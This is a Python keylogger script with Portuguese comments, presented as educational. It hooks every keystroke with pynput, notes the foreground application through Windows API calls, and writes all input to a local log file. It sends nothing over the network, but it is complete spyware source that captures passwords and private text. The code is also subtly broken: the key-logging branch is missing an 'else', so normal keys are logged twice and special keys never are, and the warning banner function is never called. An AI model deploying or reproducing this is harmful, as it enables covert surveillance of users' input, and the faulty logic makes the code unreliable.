# Importando bibliotecas
import os
import datetime
from pynput import keyboard
import psutil
import ctypes
import sys

# Monta caminho do keylogger
NOME_ARQUIVO_LOG    = "log_keylogger.txt"
PASTA_SCRIPT    = os.path.dirname(os.path.abspath(__file__))
CAMINHO_LOG = os.path.join(PASTA_SCRIPT, NOME_ARQUIVO_LOG)

app_atual   = "Desconhecido"

# Boas-vindas ao usuário
def banner_educacional():
    print("\n" + "=" * 60)
    print("KEYLOGGER EDUCACIONAL - USO DIDÁTICO APENAS")
    print("Objetivo: Demonstrar riscos de segurança digital")
    print("Alcance: Apenas essa maquina, sem envio de dados")
    print("Log salvo em: log_keylogger.txt(mesma pasta)")
    print("=" * 60)
    print(f"Iniciado em: {datetime.datetime.now().strftime('%d/%m/%Y %H:%M:%S')}")
    print("=" * 60)


# Descobrindo qual o app que está ativo, GFW = pega a API do windows; GWTP = Converte o handle em Process ID; psutil.Process = Consulta o nome oficial do processo com o PID
def obter_app_ativo():
    try:
        if sys.platform == "win32":
            hwnd = ctypes.windll.user32.GetForegroundWindow()
            pid = ctypes.c_ulong()
            ctypes.windll.user32.GetWindowThreadProcessId(hwnd, ctypes.byref(pid))
            processo = psutil.Process(pid.value)
            return processo.name().replace(".exe", "")
    except Exception:
        pass
    return "Desconhecido"

# Função de Log
def registrar(mensagem: str):
    agora = datetime.datetime.now().strftime("%H:%M:%S")
    linha = f"[{agora}] {mensagem}"
    print(linha)
    with open(CAMINHO_LOG, "a", encoding="utf-8") as f:
        f.write(linha + "\n")

TECLAS_ESPECIAIS = {
    keyboard.Key.space  : "ESPAÇO",
    keyboard.Key.enter  : "ENTER",
    keyboard.Key.backspace  : "BACKSPACE",
    keyboard.Key.tab    : "TAB",
    keyboard.Key.shift  : "SHIFT",
    keyboard.Key.ctrl_l : "CTRL (esquerdo)",
    keyboard.Key.alt_l : "ALT (esquerdo)",
    keyboard.Key.caps_lock  : "CAPS LOCK",
    keyboard.Key.esc    : "ESC",
    keyboard.Key.delete : "DELETE",
    keyboard.Key.up : "CIMA",
    keyboard.Key.down   : "BAIXO",
    keyboard.Key.left   : "ESQUERDA",
    keyboard.Key.right  : "DIREITA"
}

teclas_pressionadas = set()
def ao_pressionar(tecla):
    global app_atual
    teclas_pressionadas.add(tecla)

    #(Atalho de parada)
    if (keyboard.Key.ctrl_l in teclas_pressionadas or keyboard.Key.ctrl_r in teclas_pressionadas) and keyboard.Key.esc in teclas_pressionadas:
        registrar("Keylogger encerrado pelo usuário (CTRL + ESC)")
        return False
    
    #Mudança de app
    app_novo = obter_app_ativo()
    if app_novo != app_atual:
        app_atual = app_novo
        registrar(f"App em foco > [{app_atual}]")

    #Registrar tecla
    if hasattr(tecla, "char") and tecla.char is not None:
        registrar(f"Tecla normal > '{tecla.char}' | App: {app_atual}")
        nome = TECLAS_ESPECIAIS.get(tecla, str(tecla).replace("Key.", "").upper())
        registrar(f"Tecla especial > [{nome}] | App: {app_atual}")

def ao_soltar(tecla):
    teclas_pressionadas.discard(tecla)

with keyboard.Listener(
    on_press    = ao_pressionar,
    on_release  = ao_soltar
    )   as listener:
    listener.join()